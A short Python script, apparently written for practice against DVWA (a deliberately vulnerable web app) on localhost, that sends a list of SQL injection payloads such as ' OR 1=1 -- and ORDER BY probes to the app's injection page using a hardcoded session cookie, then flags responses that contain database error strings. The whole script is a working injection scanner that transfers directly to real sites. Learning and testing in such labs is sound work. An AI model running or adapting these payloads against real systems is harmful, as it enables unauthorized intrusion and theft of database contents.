import requests

# ✅ ADD COOKIES HERE — at the very top
cookies = {
    "PHPSESSID":"llkkbinpl49hm5m1vl197kng06",        
    "security": "low"
}

target = "http://localhost/dvwa/vulnerabilities/sqli/?id="

sqli_payloads = [
    "'",
    "' OR 1=1 --",
    "' OR '1'='1",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--"
]

print("[*] Testing SQL Injection on DVWA...")
print("-" * 40)

for payload in sqli_payloads:
    url = target + payload
    
    # ✅ ADD cookies=cookies TO EVERY REQUEST
    response = requests.get(url, cookies=cookies)
    
    errors = [
        "mysql",
        "syntax error",
        "sql",
        "warning",
        "unclosed quotation",
        "you have an error"
    ]
    
    for error in errors:
        if error in response.text.lower():
            print(f"[VULNERABLE!] Payload: {payload}")
            print(f"             Error: {error}")
            break
    else:
        print(f"[Safe] {payload}")